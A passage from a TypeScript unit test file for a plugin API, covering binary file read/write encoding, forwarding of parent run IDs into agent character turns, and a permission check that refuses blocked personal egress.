      await binCtx.fs.writeBinary("a.bin", new Uint8Array([104, 101, 108, 108, 111]))
      expect(mockInvoke).toHaveBeenNthCalledWith(
        1,
        "plugin_api_invoke",
        expect.objectContaining({
          request: expect.objectContaining({
            api: "fs:writeBinary",
            payload: { path: "a.bin", contentBase64: btoa("hello") },
          }),
        })
      )
      const read = await binCtx.fs.readBinary("a.bin")
      expect(Array.from(read)).toEqual([104, 101, 108, 108, 111])
    })

    it("forwards Bot parentRunId from active plugin execution context into agent.runCharacterTurn", async () => {
      resetPermissionGuard()
      getPermissionGuard().grant("turn-bot-plugin", "agent:control", { grantedBy: "user" })
      const turnCtx = createFullPluginContext(
        createMockPlugin({
          manifest: {
            ...mockManifest,
            id: "turn-bot-plugin",
            permissions: ["agent:control"],
          },
        }),
        mockManager
      )
      mockRunPluginAgentTurn.mockReset().mockResolvedValue({
        sessionId: "s-1",
        text: "done",
        status: "completed",
      })
      const sigA = new AbortController().signal
      const sigB = new AbortController().signal
      try {
        await withPluginExecutionContext(
          "turn-bot-plugin",
          { executionRunId: "run_bot_parent_a" },
          () =>
            withPluginExecutionContext(
              "turn-bot-plugin",
              { executionRunId: "run_bot_parent_b" },
              async () => {
                await turnCtx.agent.runCharacterTurn({
                  characterId: "char-1",
                  prompt: "fix it",
                  cwd: "/repo",
                  signal: sigB,
                })
              },
              sigB
            ),
          sigA
        )
        expect(mockRunPluginAgentTurn).toHaveBeenCalledWith(
          expect.objectContaining({ characterId: "char-1", signal: sigB }),
          {
            grantSource: { kind: "plugin", id: "turn-bot-plugin" },
            parentRunId: "run_bot_parent_b",
          }
        )
      } finally {
        mockRunPluginAgentTurn.mockReset()
      }
    })

    it("preserves reserved-turn fallback and personal-egress refusal for signal-matched agent.runCharacterTurn", async () => {
      resetPermissionGuard()
      getPermissionGuard().grant("turn-bot-guard", "agent:control", { grantedBy: "user" })
      const turnCtx = createFullPluginContext(
        createMockPlugin({
          manifest: {
            ...mockManifest,
            id: "turn-bot-guard",
            permissions: ["agent:control"],
          },
        }),
        mockManager
      )
      mockRunPluginAgentTurn.mockReset().mockResolvedValue({
        sessionId: "s-guard",
        text: "done",
        status: "completed",
      })
      const sigReserved = new AbortController().signal
      const sigBlocked = new AbortController().signal
      const { getDb } = await import("@/lib/db/schema")
      await getDb().executionRuns.put({
        id: "run_bot_outer_parent",
        kind: "bot",
        sourceId: "install_guard",
        title: "Outer Bot",
        status: "running",
        currentRevision: 0,
        startedAt: 1,
        updatedAt: 1,
      })
      try {
        await withPluginExecutionContext(
          "turn-bot-guard",
          {
            executionRunId: "unadmitted-reserved-turn",
            executionRunReserved: true,
            executionRunParentId: "run_bot_outer_parent",
          },
          async () => {
            await turnCtx.agent.runCharacterTurn({
              characterId: "char-1",
              prompt: "work",
              cwd: "/repo",
              signal: sigReserved,
            })
          },
          sigReserved
        )
        expect(mockRunPluginAgentTurn).toHaveBeenCalledWith(
          expect.objectContaining({ signal: sigReserved }),
          {
            grantSource: { kind: "plugin", id: "turn-bot-guard" },
            parentRunId: "run_bot_outer_parent",
          }
        )

        mockRunPluginAgentTurn.mockClear()
        await expect(
          withPluginExecutionContext(
            "turn-bot-guard",
            { executionRunId: "run_bot_outer_parent", personalEgressBlocked: true },
            async () => {
              await turnCtx.agent.runCharacterTurn({
                characterId: "char-1",
                prompt: "blocked",
                cwd: "/repo",
                signal: sigBlocked,
              })
            },
            sigBlocked
          )
        ).rejects.toThrow()
        expect(mockRunPluginAgentTurn).not.toHaveBeenCalled()
      } finally {
        mockRunPluginAgentTurn.mockReset()
      }
    })
  })
})
